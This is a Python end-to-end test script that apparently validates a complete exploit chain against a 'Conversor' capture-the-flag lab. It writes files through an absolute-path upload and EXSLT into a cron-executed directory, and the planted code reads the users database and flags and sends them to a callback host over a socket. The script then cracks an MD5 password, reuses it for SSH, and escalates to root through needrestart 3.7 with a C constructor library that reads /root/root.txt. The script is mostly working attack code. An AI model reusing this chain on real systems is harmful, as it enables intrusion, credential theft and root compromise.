#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import http.cookiejar
import os
import socket
import subprocess
import threading
import time
import urllib.parse
import urllib.request

BASE = "http://conversor-target"
HOST = "conversor.htb"
CALLBACK_HOST = "conversor-player"
CALLBACK_PORT = 9001
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_PASSWORD = "ConversorLab!2026"
HASH = "c3388fd8e494b53d1ed00cb5cafef74c"
opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def request(path: str, data: bytes | None = None, content_type: str | None = None):
    headers = {"Host": HOST}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(BASE + path, data=data, headers=headers)
    try:
        return opener.open(req, timeout=20)
    except urllib.error.HTTPError as exc:
        return exc


def multipart(fields: dict[str, tuple[str, bytes, str]]) -> tuple[bytes, str]:
    boundary = "----ttp-conversor-e2e-boundary"
    chunks = []
    for name, (filename, content, mime) in fields.items():
        chunks.append(
            b"--" + boundary.encode() + b"\r\n"
            + f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
            + f"Content-Type: {mime}\r\n\r\n".encode()
            + content + b"\r\n"
        )
    chunks.append(b"--" + boundary.encode() + b"--\r\n")
    return b"".join(chunks), "multipart/form-data; boundary=" + boundary


def wait_callback(timeout: int = 85) -> str:
    deadline = time.time() + timeout
    with socket.socket() as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", CALLBACK_PORT))
        server.listen(4)
        server.settimeout(2)
        while time.time() < deadline:
            try:
                conn, _ = server.accept()
                with conn:
                    conn.settimeout(10)
                    data = conn.recv(8192)
                    if data:
                        return data.decode("utf-8", "replace")
            except TimeoutError:
                continue
    raise RuntimeError("Cron callback did not arrive within the acceptance window")


def upload_script(path: str, code: str, via_xslt: bool) -> None:
    if via_xslt:
        stylesheet = f'''<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:exsl="http://exslt.org/common"
 extension-element-prefixes="exsl">
 <xsl:template match="/">
  <exsl:document href="{path}" method="text"><xsl:text>{code}</xsl:text></exsl:document>
  <html><body>Converted</body></html>
 </xsl:template>
</xsl:stylesheet>'''.encode()
        fields = {
            "xml_file": ("scan.xml", b'<?xml version="1.0"?><nmaprun><host><status state="up"/></host></nmaprun>', "application/xml"),
            "xslt_file": ("write.xslt", stylesheet, "application/xml"),
        }
    else:
        fields = {
            # The file is saved to this absolute path before XML parsing fails.
            "xml_file": (path, code.encode(), "application/octet-stream"),
            "xslt_file": ("nmap.xslt", b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>', "application/xml"),
        }
    body, ctype = multipart(fields)
    response = request("/convert", body, ctype)
    assert response.code in (200, 302, 400), response.read()[:500]


def ssh(command: str, timeout: int = 40) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["SSHPASS"] = SSH_PASSWORD
    return subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "labuser@conversor-target", command,
        ],
        env=env, text=True, capture_output=True, timeout=timeout,
    )


def main() -> None:
    response = request("/register", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code == 200, response.read()[:500]
    response = request("/login", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code == 200, response.read()[:500]
    response = request("/about")
    assert response.code == 200 and b"source_code.tar.gz" in response.read()

    xml = b'<?xml version="1.0"?><nmaprun><host><address addr="192.0.2.10" addrtype="ipv4"/><ports><port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port></ports></host></nmaprun>'
    xslt = b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html><body><h1>Normal conversion</h1></body></html></xsl:template></xsl:stylesheet>'
    body, ctype = multipart({
        "xml_file": ("scan.xml", xml, "application/xml"),
        "xslt_file": ("nmap.xslt", xslt, "application/xml"),
    })
    response = request("/convert", body, ctype)
    assert response.code == 200, response.read()[:500]
    print("PASS: registration, login, About/source route and ordinary XML/XSLT conversion", flush=True)

    received: list[str] = []
    def receive_one():
        received.append(wait_callback())

    # Independent path 1: absolute filename bypasses the upload directory.
    callback_code = (
        "import os,socket,sqlite3,pathlib\n"
        "db=sqlite3.connect('/var/www/conversor.htb/instance/users.db')\n"
        "row=db.execute(\"select username,password from users where username='labuser'\").fetchone()\n"
        "payload='PATH|'+str(os.geteuid())+'|'+open('/var/www/conversor.htb/web.txt').read().strip()+'|'+row[0]+'|'+row[1]\n"
        "s=socket.create_connection(('conversor-player',9001),10);s.sendall(payload.encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_script("/var/www/conversor.htb/scripts/ci_path_override.py", callback_code, False)
    thread.join(90)
    assert received, "No callback from absolute upload-path write"
    parts = received[0].split("|")
    assert parts[:4] == ["PATH", "33", WEB_FLAG, "labuser"], received[0]
    assert parts[4] == HASH, received[0]
    assert hashlib.md5(SSH_PASSWORD.encode()).hexdigest() == HASH
    print("PASS: os.path.join absolute upload write -> cron www-data -> Web Flag and SQLite MD5 hash", flush=True)

    # Independent path 2: libxslt EXSLT document writes into the cron directory.
    received.clear()
    exslt_code = (
        "import os,socket,pathlib\n"
        "s=socket.create_connection(('conversor-player',9001),10);"
        "s.sendall(('EXSLT|'+str(os.geteuid())).encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_script("/var/www/conversor.htb/scripts/ci_exslt.py", exslt_code, True)
    thread.join(90)
    assert received and received[0].split("|") == ["EXSLT", "33"], received
    print("PASS: libxslt EXSLT document write -> cron www-data", flush=True)

    # Recover the custom lab password from the real MD5 record and SSH.
    candidate = next((p for p in ["ConversorLab!2026", "password", "letmein"] if hashlib.md5(p.encode()).hexdigest() == HASH), None)
    assert candidate == SSH_PASSWORD
    login = ssh("id -un; cat /home/labuser/user.txt; sudo -n -l; /usr/sbin/needrestart --version")
    assert login.returncode == 0, (login.stdout, login.stderr)
    assert login.stdout.splitlines()[0] == "labuser", login.stdout
    assert USER_FLAG in login.stdout, login.stdout
    assert "/usr/sbin/needrestart" in login.stdout, login.stdout
    assert "needrestart 3.7" in login.stdout, login.stdout
    print("PASS: MD5 recovery, SSH password reuse, User Flag and vulnerable needrestart 3.7", flush=True)

    # Isolated lab verification: a real native extension must be imported by
    # needrestart's interpreter scan. A Python __init__.py was insufficient.
    # The extension only copies the lab's Root Flag into a readable proof file;
    # no setuid shell or persistent privileged helper is created.
    setup = r"""set -eu
dir=/home/labuser/.cache/ttp-conversor-pypath
mkdir -p "$dir/importlib"
cat > "$dir/hold.py" <<'PY'
import time
while True:
    time.sleep(1)
PY
setsid nohup env PYTHONPATH="$dir" /usr/bin/python3 "$dir/hold.py" >"$dir/hold.log" 2>&1 </dev/null &
echo $! > "$dir/hold.pid"
sleep 2
kill -0 "$(cat "$dir/hold.pid")"
cat > "$dir/importlib/proof.c" <<'C'
#include <fcntl.h>
#include <sys/stat.h>
#include <unistd.h>
__attribute__((constructor)) static void prove(void) {
    if (geteuid() != 0) return;
    int in = open("/root/root.txt", O_RDONLY);
    if (in < 0) return;
    int out = open("/tmp/ttp-conversor-root-proof", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (out >= 0) {
        char buf[256]; ssize_t n = read(in, buf, sizeof(buf));
        if (n > 0) (void)write(out, buf, (size_t)n);
        (void)fchmod(out, 0644);
        close(out);
    }
    close(in);
}
C
gcc -shared -fPIC -o "$dir/importlib/__init__.so" "$dir/importlib/proof.c"
test -s "$dir/importlib/__init__.so"
"""
    started = ssh(setup)
    assert started.returncode == 0, (started.stdout, started.stderr)
    preflight = ssh(r"""set -eu
pid=$(cat /home/labuser/.cache/ttp-conversor-pypath/hold.pid)
echo "PID=$pid"
echo "EXE=$(readlink /proc/$pid/exe)"
echo "CWD=$(readlink /proc/$pid/cwd)"
echo "CMDLINE=$(tr '\000' ' ' < /proc/$pid/cmdline)"
echo "PYTHONPATH=$(tr '\000' '\n' < /proc/$pid/environ | grep '^PYTHONPATH=' || true)"
test -r /proc/$pid/environ
test "$(readlink /proc/$pid/exe)" = "/usr/bin/python3.10"
tr '\000' ' ' < /proc/$pid/cmdline | grep -Fq '/home/labuser/.cache/ttp-conversor-pypath/hold.py'
tr '\000' '\n' < /proc/$pid/environ | grep -Fxq 'PYTHONPATH=/home/labuser/.cache/ttp-conversor-pypath'
""")
    assert preflight.returncode == 0, ("Python process preflight failed", preflight.stdout, preflight.stderr)
    print("PROCESS PREFLIGHT:", preflight.stdout, flush=True)
    process_table = ssh(r"""pid=$(cat /home/labuser/.cache/ttp-conversor-pypath/hold.pid)
perl -MProc::ProcessTable -MData::Dumper -e 'my $pid=shift; my $t=Proc::ProcessTable->new; print Dumper([grep { $_->pid == $pid } @{$t->table}]);' "$pid"
""")
    print("PROC::PROCESSTABLE:", process_table.stdout, process_table.stderr, flush=True)
    escalate = ssh("sudo -n /usr/sbin/needrestart -vv", timeout=90)
    print("NEEDRESTART STDOUT:", escalate.stdout[-3000:], flush=True)
    print("NEEDRESTART STDERR:", escalate.stderr[-3000:], flush=True)
    pid_line = next((line for line in preflight.stdout.splitlines() if line.startswith("PID=")), "")
    target_pid = pid_line.split("=", 1)[1] if pid_line else ""
    expected_source = "/home/labuser/.cache/ttp-conversor-pypath/hold.py"
    if not target_pid or f"[Core] #{target_pid} is a NeedRestart::Interp::Python" not in escalate.stderr or f"[Python] #{target_pid}: source={expected_source}" not in escalate.stderr:
        diagnostics = ssh("ps -eo pid,ppid,uid,comm,args; echo PROC; ls -l /proc/[0-9]*/exe 2>/dev/null | grep python || true", timeout=30)
        raise AssertionError(("needrestart did not identify the attacker-controlled Python process", preflight.stdout, escalate.stdout, escalate.stderr, diagnostics.stdout))
    proof = ssh("cat /tmp/ttp-conversor-root-proof", timeout=30)
    assert proof.returncode == 0 and proof.stdout.strip() == ROOT_FLAG, (
        "needrestart did not load the root-context extension; "
        "verify interpreter scan and process PYTHONPATH",
        escalate.stdout[-1500:], escalate.stderr[-1500:], proof.stdout, proof.stderr,
    )
    print("PASS: needrestart v3.7 privileged interpreter import -> exact Root Flag", flush=True)
    print("Conversor independent full-chain E2E: PASS", flush=True)


if __name__ == "__main__":
    main()
